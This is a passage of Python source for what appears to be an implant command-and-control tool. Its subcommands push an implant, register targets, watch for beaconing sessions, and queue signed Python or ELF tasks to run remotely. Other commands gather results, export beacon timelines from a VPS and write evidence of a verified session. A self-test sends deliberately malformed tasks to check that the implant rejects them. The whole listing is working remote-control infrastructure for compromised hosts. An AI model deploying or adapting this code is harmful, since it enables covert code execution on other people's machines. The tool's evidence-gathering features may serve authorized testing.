        dl = [e for e in evs if e["ev"] == "delivered" and e.get("id") == t["id"]]
        rs = [e for e in evs if e["ev"] in ("result", "task_rejected") and e.get("id") == t["id"]]
        pl = json.loads(open(os.path.join(ed, "tasks", t["file"] + ".payload.json")).read())
        o = {"id": t["id"], "hs": hs[0]["t"] if hs else None, "created_local_adj": round(t["created_local"] + skew, 3),
             "queued": q[0]["t"] if q else None, "delivered": dl[0]["t"] if dl else None, "result": rs[0]["t"] if rs else None,
             "payload_sid_matches_session": pl["sid"] == sid, "delivered_authed": bool(dl and dl[0].get("authed")),
             "result_authed": bool(rs and rs[0].get("authed"))}
        seq = [o["hs"], o["queued"], o["delivered"], o["result"]]
        o["ok"] = (None not in seq and seq == sorted(seq) and o["created_local_adj"] > o["hs"] - 2 and o["payload_sid_matches_session"]
                   and o["delivered_authed"] and o["result_authed"])
        order.append(o)
    others = [e for e in tl["events"] if e["ev"] in ("hs_ok", "hs_refused")]
    import calendar
    pre = [b for b in tl["beacons"] if -1 <= s["hs_t"] - calendar.timegm(time.strptime(b["ts"], "%Y-%m-%dT%H:%M:%SZ")) <= 60]
    checks.append(_check("timeline-order", order and all(o["ok"] for o in order), tasks=order))
    allok = all(c["ok"] for c in checks) and len(checks) == len(steps) + 1
    verdict = {"verdict": "VERIFIED" if allok else "FAILED", "canary": canary, "sid": sid, "generated": stamp,
               "session": {k: s.get(k) for k in ("hs_t", "src", "ua", "tok", "pid", "cmd", "chain", "implant_sha256", "a_hash")},
               "handshakes_for_canary": [{k: e.get(k) for k in ("iso", "ev", "why", "sid", "src", "pid", "cmd")} for e in others],
               "alerts": tl.get("alerts", []), "clock_skew_vps_minus_local_s": skew, "checks": checks, "tasks": tasks,
               "audit_stage1_beacons_within_60s_before_handshake": [{k: b.get(k) for k in ("ts", "path", "ua")} for b in pre],
               "notes": ["every task payload is signed over (id, canary, sid, nonce, not_after, code); sid = H(A|B|m) depends on "
                         "fresh DH values from this handshake, so no task could have been signed before the handshake",
                         "tasks travel only inside the session channel (sealed under the session key); results are only accepted "
                         "from the session, the canary of a result comes from the session, never from the message"]}
    json.dump(verdict, open(os.path.join(ed, "verdict.json"), "w"), indent=1)
    say("audit: %d stage-1 beacon(s) for this canary in the 60 s before the handshake; %d handshake attempt(s) for it in total; %d alert(s)"
        % (len(pre), len(others), len(verdict["alerts"])))
    say("%s  evidence: %s" % (verdict["verdict"], ed))
    if allok:
        open(os.path.join(LOCAL, canary, ".proven-" + sid), "w").write(ed + "\n")
    return ed, allok


def cmd_prove(a):
    ed, ok = prove(a.canary, a.wait, a.steps, a.sid)
    sys.exit(0 if ok else 1)


# ------------------------------------------------------------------ timeline
R_TL = r'''
c = A["c"]
reg = None
try:
    reg = json.load(open(os.path.join(V2, "reg", c + ".json"))); reg.pop("kc", None)
except Exception: pass
sids = set(reg["sids"]) if reg else set()
evs = []
try:
    for l in open(os.path.join(V2, "timeline.jsonl")):
        try: e = json.loads(l)
        except Exception: continue
        if e.get("canary") == c or e.get("sid") in sids:
            evs.append(e)
        elif e["ev"] == "unauth" and not e.get("canary"):
            evs.append(dict(e, unattributed=True))
except OSError: pass
mine = [e["t"] for e in evs if not e.get("unattributed")]
lo = min(mine + ([reg["created"]] if reg else [])) - 60 if (mine or reg) else 0
hi = max(mine) + 60 if mine else time.time()
evs = [e for e in evs if not e.get("unattributed") or lo <= e["t"] <= hi]
al = []
try:
    al = [json.loads(l) for l in open(os.path.join(V2, "alerts.jsonl")) if c in l]
except OSError: pass
sess = []
for s in sids:
    try: sess.append(json.load(open(os.path.join(V2, "sessions", s + ".json"))))
    except Exception: pass
bc = []
if A.get("log"):
    import subprocess
    r = subprocess.run(["grep", "-F", "-h", c, A["log"]], capture_output=True, text=True)
    for l in r.stdout.splitlines()[:200]:
        try:
            j = json.loads(l)
        except Exception: continue
        if j.get("body_b64"): continue
        bc.append({"ts": j["ts"], "src": j["src"], "method": j["method"], "path": j["path"][:200], "ua": j["headers"].get("User-Agent"),
                   "body": j.get("body", "")[:1500]})
out({"canary": c, "registration": reg, "sessions": sess, "events": evs, "alerts": al, "beacons": bc, "exported_vps": time.time()})
'''


def export_timeline(canary):
    c = conf()
    tl = rpy(R_TL, c=canary, log=c.get("sink_log"))
    ev = [e for e in tl["events"] if not e.get("unattributed")]
    hs_ok = [e for e in ev if e["ev"] == "hs_ok"]
    tl["summary"] = {
        "handshakes_accepted": len(hs_ok),
        "handshakes_refused": [{k: e.get(k) for k in ("iso", "why", "src", "pid", "cmd")} for e in ev if e["ev"] == "hs_refused"],
        "deliveries": sum(e["ev"] == "delivered" for e in ev),
        "deliveries_all_authed": all(e.get("authed") for e in ev if e["ev"] == "delivered"),
        "results": sum(e["ev"] == "result" for e in ev),
        "rejections": [{k: e.get(k) for k in ("iso", "id", "why")} for e in ev if e["ev"] == "task_rejected"],
        "unauthenticated_requests_in_window": sum(1 for e in tl["events"] if e["ev"] == "unauth"),
        "beacons": len(tl["beacons"]),
    }
    return tl


def cmd_timeline(a):
    tl = export_timeline(a.canary)
    o = a.o or os.path.join(LOCAL, a.canary, "timeline-%s.json" % time.strftime("%Y%m%dT%H%M%SZ", time.gmtime()))
    os.makedirs(os.path.dirname(os.path.abspath(o)), exist_ok=True)
    json.dump(tl, open(o, "w"), indent=1)
    print(json.dumps(tl["summary"], indent=1))
    print("timeline:", os.path.abspath(o))


# ------------------------------------------------------------------ watch
def cmd_watch(a):
    running = {}
    print("watching %s for new sessions (Ctrl-C to stop)" % v2dir(), flush=True)
    while True:
        try:
            j = sessions()
        except SystemExit as e:
            print(time.strftime("%H:%M:%SZ"), "list failed:", e, flush=True)
            time.sleep(a.interval)
            continue
        for s in j["sessions"]:
            key = s["sid"]
            if s["end"] <= j["now"] + 60 or key in running or os.path.exists(os.path.join(LOCAL, s["canary"], ".proven-" + key)):
                continue
            os.makedirs(os.path.join(LOCAL, s["canary"]), exist_ok=True)

            def job(s=s):
                try:
                    ed, ok = prove(s["canary"], 0, "abcd", s["sid"], quiet=True)
                    print(time.strftime("%H:%M:%SZ"), s["canary"], s["sid"][:12], "VERIFIED" if ok else "FAILED", ed, flush=True)
                except BaseException as e:   # noqa: B902 - keep watching
                    print(time.strftime("%H:%M:%SZ"), s["canary"], "prove error:", repr(e), flush=True)
            th = threading.Thread(target=job, daemon=True)
            running[key] = th
            print(time.strftime("%H:%M:%SZ"), "new session", s["sid"][:12], s["canary"], "-> prove", flush=True)
            th.start()
        if a.once:
            for th in running.values():
                th.join()
            return
        time.sleep(a.interval)


# ------------------------------------------------------------------ self-test helpers
def cmd_badtask(a):
    s, _ = live_session(a.canary)
    if not s:
        die("no live session for %s" % a.canary)
    sid, now = s["sid"], int(time.time())
    tid = "bad-%s-%s" % (a.kind, secrets.token_hex(2))
    d = task_payload(a.canary, sid, "py", "print('SHOULD-NOT-RUN-%s')" % a.kind, 10, tid=tid)
    if a.kind == "ctflip":
        upload(a.canary, sid, [], flip=True)
        print("next reply to session %s will be corrupted in transit (implant must drop it, poll 'bad' counter rises)" % sid[:12])
        return
    if a.kind == "unsigned":
        p, sg = canon(d), secrets.token_bytes(384)
    elif a.kind == "tampered":
        p0, sg = signed(dict(d, b="print('harmless')"))
        p = canon(d)
    elif a.kind == "expired":
        p, sg = signed(dict(d, na=now - 60))
    elif a.kind == "othersession":
        p, sg = signed(dict(d, sid=secrets.token_hex(16)))
    elif a.kind == "othertarget":
        p, sg = signed(dict(d, can="selftest-someone-else"))
    else:   # replay: one valid task queued twice (two files, one poll) -> the second copy must be refused
        p, sg = signed(dict(d, b="print('replay-probe-ran-once')"))
        upload(a.canary, sid, [(tid, blob(p, sg)), (tid + "-dup", blob(p, sg))])
        print("queued %s twice" % tid)
        return
    upload(a.canary, sid, [(tid, blob(p, sg))])
    print("queued %s (local verify: %s)" % (tid, verify(p, sg)))


def main():
    ap = argparse.ArgumentParser(description=__doc__, formatter_class=argparse.RawDescriptionHelpFormatter)
    sp = ap.add_subparsers(dest="cmd", required=True)
    p = sp.add_parser("keygen"); p.add_argument("--force", action="store_true"); p.set_defaults(f=cmd_keygen)
    p = sp.add_parser("init"); p.set_defaults(f=cmd_init)
    p = sp.add_parser("render"); p.set_defaults(f=cmd_render)
    p = sp.add_parser("push-implant"); p.set_defaults(f=cmd_push_implant)
    p = sp.add_parser("register"); p.add_argument("canary", type=canary_arg); p.add_argument("--ttl", type=ttl, default=12 * 3600)
    p.add_argument("--max", type=int, default=1); p.add_argument("--force", action="store_true"); p.set_defaults(f=cmd_register)
    p = sp.add_parser("unregister"); p.add_argument("canary", type=canary_arg); p.set_defaults(f=cmd_unregister)
    p = sp.add_parser("list"); p.set_defaults(f=cmd_list)
    p = sp.add_parser("queue"); p.add_argument("canary", type=canary_arg)
    g = p.add_mutually_exclusive_group(required=True); g.add_argument("--py"); g.add_argument("--elf")
    p.add_argument("--arg", action="append"); p.add_argument("--sid"); p.add_argument("--ttl", type=ttl, default=300)
    p.add_argument("--timeout", type=int, default=60); p.add_argument("--id"); p.set_defaults(f=cmd_queue)
    p = sp.add_parser("results"); p.add_argument("canary", type=canary_arg); p.add_argument("--full", action="store_true")
    p.set_defaults(f=cmd_results)
    p = sp.add_parser("prove"); p.add_argument("canary", type=canary_arg); p.add_argument("--wait", type=int, default=600)
    p.add_argument("--steps", default="abcd"); p.add_argument("--sid"); p.set_defaults(f=cmd_prove)
    p = sp.add_parser("timeline"); p.add_argument("canary", type=canary_arg); p.add_argument("-o"); p.set_defaults(f=cmd_timeline)
    p = sp.add_parser("watch"); p.add_argument("--interval", type=int, default=10); p.add_argument("--once", action="store_true")
    p.set_defaults(f=cmd_watch)
    p = sp.add_parser("badtask"); p.add_argument("canary", type=canary_arg)
    p.add_argument("kind", choices=["unsigned", "tampered", "expired", "othersession", "othertarget", "replay", "ctflip"])
    p.set_defaults(f=cmd_badtask)
    a = ap.parse_args()
    a.f(a)


if __name__ == "__main__":
    main()
